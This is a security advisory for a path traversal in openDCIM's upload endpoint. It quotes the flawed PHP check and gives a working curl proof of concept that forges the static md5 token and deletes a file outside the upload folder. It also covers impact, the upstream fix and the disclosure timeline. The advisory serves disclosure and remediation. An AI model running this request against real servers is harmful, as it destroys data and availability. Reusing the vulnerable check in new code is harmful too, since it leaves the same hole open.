# (Path Traversal) openDCIM upload endpoint lets any user with write access delete arbitrary files on the server

**Product:** openDCIM (https://github.com/opendcim/openDCIM)
**Affected versions:** <= 26.01 (latest release; also master before the fix)
**Fixed:** commit ecbd3a08842b52e8b351fce4513dbea9469dc770 (2026-11-17, "Update upload function"); no release with the fix at the time of publication
**CWE:** Improper Limitation of a Pathname to a Restricted Directory (CWE-22), leading to External Control of File Name or Path (CWE-73)
**CVSS 3.1:** 6.5 (AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H)
**Credit:** Nathan Lima (M4ru-0x03)

## Summary

`scripts/uploadifive.php`, the endpoint behind the picture and drawing upload widget, has a delete action that takes the name of the file to remove from the request and only rejects names that start with dots followed by a slash. A name with `../` segments after its first character passes the check and is handed to `unlink()`, so any account with the WriteAccess permission (a global, non-administrator permission) can delete any file the web server process can write to, not only files in the upload folder. The token the endpoint checks first is not a secret: it is `md5('unique_salt' . timestamp)` with the timestamp chosen by the caller.

## Details

In 26.01, `scripts/uploadifive.php`:

    $verifyToken = md5('unique_salt' . $_POST['timestamp']);
    if ((!empty($_FILES) || isset($_POST['filename']) ) && $_POST['token'] == $verifyToken && ($person->WriteAccess || $person->SiteAdmin)) {
        $uploadDir  = '..'.DIRECTORY_SEPARATOR.$uploadDir;
        if(empty($_FILES)){
            if(!preg_match('/^(\.*)?(\/|\\\)/',$_POST['filename'])){
                $targetFile=$uploadDir.DIRECTORY_SEPARATOR.$_POST['filename'];
                unlink($targetFile);
            }

The regular expression is anchored at the start of the string and only matches an optional run of dots immediately followed by a slash or backslash. A name such as `pictures/../../../../../../../../tmp/x` does not match, so it is joined to the upload directory unchanged and the operating system resolves the `../` segments when `unlink()` runs. The upload directory itself (`dir`) is restricted to the configured paths or to a path under `assets/` without `..`, but that restriction is never applied to `filename`.

`WriteAccess` (`classes/People.class.php`) is a plain boolean on the user account, not scoped to a department, and is the normal permission for staff who edit the inventory.

## Proof of concept

Tested on a local Docker install of the 26.01 release (PHP 8.2, Apache basic auth, MariaDB 10.11) with a user `writer` (ReadAccess and WriteAccess) and a file `/tmp/odc-canary-w` owned by the web server user.

    TS=1700000000
    TOKEN=$(printf 'unique_salt%s' $TS | md5sum | cut -d' ' -f1)
    curl -u writer:writerpass -X POST http://HOST/scripts/uploadifive.php \
      --data-urlencode "dir=assets/" \
      --data-urlencode "filename=pictures/../../../../../../../../tmp/odc-canary-w" \
      --data-urlencode "timestamp=$TS" --data-urlencode "token=$TOKEN"
    {"status":0,"msg":""}

After the request `/tmp/odc-canary-w` no longer exists. A user without WriteAccess gets `{"status":1,"msg":"You must be a site admin to add images"}` and the file is kept.

## Impact

Any user with the WriteAccess permission can delete arbitrary files writable by the web server process outside the upload folders: other users' uploaded pictures and drawings, configuration or application files in a writable web root, logs. This can cause data loss and break the application (denial of service). CWE-22 leading to CWE-73.

## Fix

Fixed upstream in commit ecbd3a08842b52e8b351fce4513dbea9469dc770, which rewrites the script: the delete path now keeps only `basename()` of the name, requires an allowed image extension, checks that `dir` resolves inside `assets/` with `realpath()`, and replaces the static token with the session CSRF token. Users should upgrade to the first release that includes it.

## Timeline

- 2026-10-11: reported privately to the maintainer through GitHub Security Advisory GHSA-frp3-gx2x-2864.
- 2026-11-17: fix committed upstream (ecbd3a0).
- 2026-12-18: the maintainer closed the advisory as addressed without publishing it, so no CVE was requested through GitHub.
- 2026-12-19: advisory published.
